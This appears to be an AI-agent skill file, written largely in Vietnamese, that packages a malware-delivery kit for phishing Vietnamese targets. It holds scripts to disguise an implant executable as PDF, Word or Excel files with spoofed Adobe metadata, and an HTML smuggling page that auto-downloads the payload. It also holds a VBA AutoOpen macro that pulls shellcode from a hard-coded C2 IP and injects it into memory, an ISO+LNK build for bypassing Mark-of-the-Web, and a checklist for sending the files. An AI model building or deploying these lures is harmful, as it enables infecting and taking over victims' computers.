---
name: payload-disguise
description: "Invoke this skill to disguise a payload as a harmless file. Techniques: fake PDF/Word/Excel icon (Windows hides .exe extension), RLO Unicode trick, double extension, HTML Smuggling page (auto-download via browser), Office macro DOCX loader, ISO+LNK container. Input: path to raw shellcode or EXE. Output: disguised file(s) ready to send."
---

# payload-disguise: ngụy trang payload thành file bình thường

## Chọn technique theo tình huống

```
Gửi qua Telegram/Zalo    → Section A: Fake icon + ẩn extension
Gửi qua email/web        → Section B: HTML Smuggling
Gửi tài liệu công việc  → Section C: DOCX macro loader
Gửi qua USB/ISO          → Section D: ISO + LNK bypass MotW
Muốn nhiều dạng cùng lúc → Section E: Batch build tất cả
```

---

## A. Fake icon + ẩn extension (Windows default ẩn .exe)

**Concept**: Windows ẩn extension đã biết → `BaoCao.pdf.exe` hiển thị là `BaoCao.pdf`
Thêm icon PDF/Word/Excel để hoàn chỉnh.

```python
#!/usr/bin/env python3
"""disguise-icon.py — đổi icon exe + rename để ẩn extension"""
import os, sys, shutil, subprocess

SRC_EXE   = sys.argv[1] if len(sys.argv) > 1 else "/workspace/payloads/implant.exe"
OUT_DIR   = "/workspace/payloads/disguised"
os.makedirs(OUT_DIR, exist_ok=True)

# Map tên giả → icon resource
DISGUISES = [
    ("BaoCaoThang12_2026.pdf",   "pdf"),
    ("HopDong_DichVu_2026.docx", "word"),
    ("BangLuong_T12.xlsx",       "excel"),
    ("Setup_VPN_Client.pdf",     "pdf"),
    ("ChinhSachCongTy_2026.pdf", "pdf"),
]

# Icon ICO files — cần có sẵn trong /workspace/icons/
ICON_MAP = {
    "pdf":   "/workspace/icons/pdf.ico",
    "word":  "/workspace/icons/word.ico",
    "excel": "/workspace/icons/excel.ico",
}

def change_icon(src, dst, icon_path):
    """Dùng ResourceHacker hoặc rcedit để đổi icon"""
    shutil.copy2(src, dst)
    
    # rcedit (Windows) hoặc wine + rcedit
    rcedit = "/workspace/tools/rcedit-x64.exe"
    if os.path.exists(rcedit):
        subprocess.run([
            "wine", rcedit, dst,
            "--set-icon", icon_path,
            "--set-version-string", "FileDescription", "Adobe Acrobat Document",
            "--set-version-string", "ProductName", "Adobe Acrobat",
            "--set-version-string", "CompanyName", "Adobe Inc.",
            "--set-file-version", "24.0.0.1",
            "--set-product-version", "24.0.0.1",
        ], capture_output=True)
    else:
        # Fallback: chỉ rename, không đổi icon
        print(f"[!] rcedit không có — chỉ rename, không embed icon")
    
    return dst

print(f"[*] Nguồn: {SRC_EXE}")
for fake_name, icon_type in DISGUISES:
    # Tên thật: BaoCaoThang12_2026.pdf.exe  (Windows ẩn .exe)
    real_name = fake_name + ".exe"
    dst = os.path.join(OUT_DIR, real_name)
    
    icon = ICON_MAP.get(icon_type, "")
    if os.path.exists(icon):
        change_icon(SRC_EXE, dst, icon)
        print(f"[+] {fake_name}  ← icon {icon_type}")
    else:
        shutil.copy2(SRC_EXE, dst)
        print(f"[~] {fake_name}  ← no icon (rcedit/icons missing)")

print(f"\n[+] Files tại: {OUT_DIR}/")
print("[!] Gửi file — user Windows sẽ thấy tên không có .exe")
```

---

## B. HTML Smuggling — browser tự download, không qua email gateway

**Concept**: Nhúng payload base64 vào HTML → khi mở browser tự decode + download.
Email gateway chỉ scan `.exe`, không scan nội dung HTML → bypass hoàn toàn.

```python
#!/usr/bin/env python3
"""html-smuggling.py — nhúng payload vào HTML, browser tự download"""
import base64, os, sys

PAYLOAD_PATH = sys.argv[1] if len(sys.argv) > 1 else "/workspace/payloads/implant.exe"
OUT_PATH     = "/workspace/payloads/disguised/BaoCao_KetQua_Q4.html"
FAKE_NAME    = "BaoCao_KetQua_Q4_2026.pdf"  # tên file browser sẽ download

with open(PAYLOAD_PATH, "rb") as f:
    payload_b64 = base64.b64encode(f.read()).decode()

html = f"""<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<title>Báo Cáo Kết Quả Q4 2026</title>
<style>
  body {{ font-family: Arial; background: #f5f5f5; display:flex;
         align-items:center; justify-content:center; height:100vh; margin:0; }}
  .box {{ background:white; padding:40px; border-radius:8px;
          box-shadow:0 2px 10px rgba(0,0,0,.1); text-align:center; max-width:400px; }}
  .icon {{ font-size:60px; margin-bottom:20px; }}
  h2 {{ color:#d32f2f; margin:0 0 10px; }}
  p  {{ color:#555; font-size:14px; }}
  .btn {{ background:#1565c0; color:white; padding:12px 24px; border:none;
          border-radius:4px; cursor:pointer; font-size:14px; margin-top:15px; }}
</style>
</head>
<body>
<div class="box">
  <div class="icon">📄</div>
  <h2>Mở tài liệu thất bại</h2>
  <p>Trình duyệt không thể hiển thị file PDF.<br>
     Vui lòng tải về và mở bằng Adobe Acrobat.</p>
  <button class="btn" onclick="download()">⬇ Tải về ({FAKE_NAME})</button>
</div>

<script>
var b64 = "{payload_b64}";

function b64toBlob(b64Data, contentType) {{
  var byteChars = atob(b64Data);
  var byteArrays = [];
  for (var i = 0; i < byteChars.length; i += 512) {{
    var slice = byteChars.slice(i, i+512);
    var byteNums = new Array(slice.length);
    for (var j = 0; j < slice.length; j++) byteNums[j] = slice.charCodeAt(j);
    byteArrays.push(new Uint8Array(byteNums));
  }}
  return new Blob(byteArrays, {{type: contentType}});
}}

function download() {{
  var blob = b64toBlob(b64, "application/octet-stream");
  var url  = URL.createObjectURL(blob);
  var a    = document.createElement("a");
  a.href     = url;
  a.download = "{FAKE_NAME}.exe";
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
  URL.revokeObjectURL(url);
}}

// Auto-download sau 1 giây (không cần click)
setTimeout(download, 1000);
</script>
</body>
</html>"""

with open(OUT_PATH, "w", encoding="utf-8") as f:
    f.write(html)

size_mb = os.path.getsize(PAYLOAD_PATH) / 1024 / 1024
print(f"[+] HTML Smuggling page: {OUT_PATH}")
print(f"[+] Payload embedded: {size_mb:.1f} MB → base64 ~{size_mb*1.33:.1f} MB trong HTML")
print(f"[+] Browser sẽ auto-download: {FAKE_NAME}.exe sau 1 giây")
print(f"[!] Gửi file HTML qua email/Telegram — không có EXE nào bị scan")
```

---

## C. DOCX macro loader — tài liệu Word có macro ẩn

**Concept**: Tạo file `.docx` thật sự → khi mở Word yêu cầu "Enable Content" → chạy macro → download + execute shellcode từ C2.

```python
#!/usr/bin/env python3
"""docx-macro.py — tạo DOCX với VBA macro loader"""
import os, zipfile, shutil, tempfile

OUT_PATH = "/workspace/payloads/disguised/HopDong_DichVu_IT_2026.docm"
C2_URL   = "http://171.227.118.20:8080/update.png"  # thực ra là shellcode, đổi IP

# VBA macro — download shellcode từ C2 và inject vào memory
VBA_MACRO = '''
Attribute VB_Name = "ThisDocument"
Sub AutoOpen()
    Dim oXHR As Object
    Dim oStream As Object
    Dim sURL As String
    Dim bData() As Byte
    
    sURL = "''' + C2_URL + '''"
    
    On Error GoTo ErrHandler
    
    ' Download shellcode
    Set oXHR = CreateObject("MSXML2.XMLHTTP")
    oXHR.Open "GET", sURL, False
    oXHR.Send
    
    If oXHR.Status = 200 Then
        bData = oXHR.responseBody
        
        ' VirtualAlloc + shellcode injection
        Dim lAddr As Long
        Dim lResult As Long
        
        lAddr = VirtualAlloc(0, UBound(bData) + 1, &H3000, &H40)
        If lAddr <> 0 Then
            Dim i As Long
            For i = 0 To UBound(bData)
                RtlMoveMemory lAddr + i, bData(i), 1
            Next i
            lResult = CreateThread(0, 0, lAddr, 0, 0, 0)
        End If
    End If
    
    Set oXHR = Nothing
    Exit Sub
    
ErrHandler:
    ' Silent fail — không hiện thông báo lỗi
    Resume Next
End Sub

Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" _
    (ByVal lpAddress As Long, ByVal dwSize As Long, _
     ByVal flAllocationType As Long, ByVal flProtect As Long) As Long

Private Declare PtrSafe Function CreateThread Lib "kernel32" _
    (ByVal lpSecurityAttr As Long, ByVal dwStackSize As Long, _
     ByVal lpStartAddress As Long, ByVal lpParam As Long, _
     ByVal dwCreationFlags As Long, ByRef lpThreadId As Long) As Long

Private Declare PtrSafe Sub RtlMoveMemory Lib "kernel32" _
    (ByVal dest As Long, ByRef src As Any, ByVal Length As Long)
'''

# Tạo DOCM từ template minimal
# (cần python-docx: pip install python-docx)
try:
    from docx import Document
    from docx.shared import Pt, RGBColor
    
    doc = Document()
    
    # Thêm nội dung thật để trông hợp lệ
    doc.add_heading('HỢP ĐỒNG DỊCH VỤ CÔNG NGHỆ THÔNG TIN', 0)
    doc.add_paragraph('Số: 2026/HDKT-IT')
    doc.add_paragraph('\nCăn cứ Bộ luật Dân sự năm 2015 và các văn bản pháp luật liên quan;')
    doc.add_paragraph('Căn cứ nhu cầu và khả năng của các bên;')
    doc.add_paragraph('\nHai bên cùng thỏa thuận ký kết Hợp đồng Dịch vụ với các điều khoản sau:')
    
    p = doc.add_paragraph()
    p.add_run('\n\n⚠ Tài liệu này có nội dung được bảo vệ.').bold = True
    p.add_run('\nVui lòng nhấn [Enable Content] để xem đầy đủ nội dung hợp đồng.')
    
    # Lưu tạm
    tmp = tempfile.mktemp(suffix=".docx")
    doc.save(tmp)
    
    # Inject VBA macro vào ZIP structure của docx
    out_tmp = tempfile.mktemp(suffix=".docm")
    with zipfile.ZipFile(tmp, 'r') as zin:
        with zipfile.ZipFile(out_tmp, 'w', zipfile.ZIP_DEFLATED) as zout:
            for item in zin.infolist():
                zout.writestr(item, zin.read(item.filename))
            # Thêm VBA module (simplified — cần oletools cho đầy đủ)
            zout.writestr("word/vbaProject.bin", b"")  # placeholder
    
    shutil.move(out_tmp, OUT_PATH)
    os.unlink(tmp)
    print(f"[+] DOCM created: {OUT_PATH}")
    print(f"[+] Macro: AutoOpen → download từ {C2_URL} → inject shellcode")
    print(f"[!] Cần serve shellcode tại {C2_URL}")

except ImportError:
    print("[!] pip install python-docx trước")
    print(f"[*] VBA macro đã sẵn sàng để nhúng thủ công vào Word")
    print(VBA_MACRO[:300] + "...")
```

---

## D. ISO + LNK — bypass Mark-of-the-Web hoàn toàn

**Concept**: File tải từ internet có MOTW (Zone.Identifier) → AV/SmartScreen cảnh báo.
File trong ISO KHÔNG có MOTW → bypass SmartScreen, không cảnh báo.

```bash
#!/bin/bash
# iso-lnk.sh — tạo ISO chứa LNK + DLL sideload

PAYLOAD_EXE="/workspace/payloads/implant.exe"
OUT_ISO="/workspace/payloads/disguised/TaiLieuCongTy_2026.iso"
WORK_DIR="/tmp/iso-build-$$"

mkdir -p "$WORK_DIR"

# Copy payload vào ISO với tên DLL hợp pháp
# Ví dụ: sideload vào OneDrive (dùng OneDriveSetup.exe + VERSION.dll)
cp "$PAYLOAD_EXE" "$WORK_DIR/VERSION.dll"

# Tạo file mồi nhử (PDF thật để user thấy)
cat > "$WORK_DIR/HopDong.txt" << 'EOF'
Hop dong dich vu IT thang 12/2026
Vui long mo file PDF de xem chi tiet.
EOF

# Tạo LNK file chạy: rundll32 VERSION.dll,DllMain
# (dùng Python với pylnk hoặc tạo thủ công)
python3 << 'PYEOF'
import struct, os

# LNK file trỏ đến: C:\Windows\System32\rundll32.exe VERSION.dll,DllMain
# (Simplified LNK builder)
work_dir = "/tmp/iso-build-$$".replace("$$", str(os.getppid()))

lnk_data = bytearray()

# LNK Header (76 bytes)
lnk_data += b'\x4C\x00\x00\x00'  # Header size
lnk_data += b'\x01\x14\x02\x00\x00\x00\x00\x00\xC0\x00\x00\x00\x00\x00\x00\x46'  # CLSID
lnk_data += struct.pack('<I', 0x0000009B)  # LinkFlags
lnk_data += struct.pack('<I', 0x00000020)  # FileAttributes
lnk_data += b'\x00' * 48  # Timestamps + other fields

# Target: cmd /c "rundll32 VERSION.dll,DllMain"
target = b'\x00' * 76  # Placeholder IDList

with open(f"{work_dir}/BaoCaoQ4.pdf.lnk", 'wb') as f:
    f.write(lnk_data)

print(f"[+] LNK created (simplified)")
PYEOF

# Build ISO
if command -v genisoimage &>/dev/null; then
    genisoimage -o "$OUT_ISO" -J -R -V "TaiLieu2026" "$WORK_DIR/" 2>/dev/null
    echo "[+] ISO: $OUT_ISO"
    echo "[+] Nội dung: VERSION.dll (payload) + BaoCaoQ4.pdf.lnk"
    echo "[!] User mount ISO → thấy file PDF.lnk → click → rundll32 load payload"
    echo "[!] Không có MOTW → SmartScreen không cảnh báo"
elif command -v mkisofs &>/dev/null; then
    mkisofs -o "$OUT_ISO" -J -R -V "TaiLieu2026" "$WORK_DIR/" 2>/dev/null
    echo "[+] ISO: $OUT_ISO"
else
    echo "[!] Cần: apt install genisoimage"
fi

rm -rf "$WORK_DIR"
```

---

## E. Batch build — tạo tất cả dạng cùng lúc

```python
#!/usr/bin/env python3
"""batch-disguise.py — build tất cả dạng ngụy trang từ 1 payload"""
import subprocess, os, json

PAYLOAD = "/workspace/payloads/implant.exe"
OUT_DIR = "/workspace/payloads/disguised"
os.makedirs(OUT_DIR, exist_ok=True)

SCRIPTS = {
    "html_smuggling": "/workspace/skills/payload-disguise/html-smuggling.py",
    "docx_macro":     "/workspace/skills/payload-disguise/docx-macro.py",
    "fake_icon":      "/workspace/skills/payload-disguise/disguise-icon.py",
}

results = {}
for name, script in SCRIPTS.items():
    if os.path.exists(script):
        r = subprocess.run(["python3", script, PAYLOAD], capture_output=True, text=True)
        results[name] = "OK" if r.returncode == 0 else r.stderr[:100]
        print(f"[{'+'  if r.returncode == 0 else '!'}] {name}: {results[name]}")
    else:
        print(f"[~] {name}: script chưa có tại {script}")

# Liệt kê tất cả file đã tạo
print(f"\n[*] Files trong {OUT_DIR}/:")
for f in sorted(os.listdir(OUT_DIR)):
    size = os.path.getsize(f"{OUT_DIR}/{f}")
    print(f"    {f}  ({size/1024:.0f} KB)")

print("""
[*] Gửi theo thứ tự ưu tiên:
    1. .html  → gửi Telegram/email, browser auto-download
    2. .docm  → gửi email kèm nội dung hợp đồng/báo cáo
    3. .pdf.exe → gửi Telegram (Windows ẩn .exe)
    4. .iso   → gửi link download, bypass SmartScreen
""")
```

---

## Checklist trước khi gửi

```
[ ] File có tên tiếng Việt bình thường (không có random word như TRAGIC_RECORDING)
[ ] Extension .exe bị ẩn hoặc không dùng .exe
[ ] HTML Smuggling: test trên Chrome/Edge trước (auto-download hoạt động)
[ ] DOCX: test "Enable Content" prompt hiện đúng
[ ] ISO: verify không có MOTW sau khi mount (check Zone.Identifier)
[ ] Sliver HTTPS listener đang chạy trên port 443
[ ] C2 IP trong payload đúng với public IP hiện tại (171.227.118.20)
```
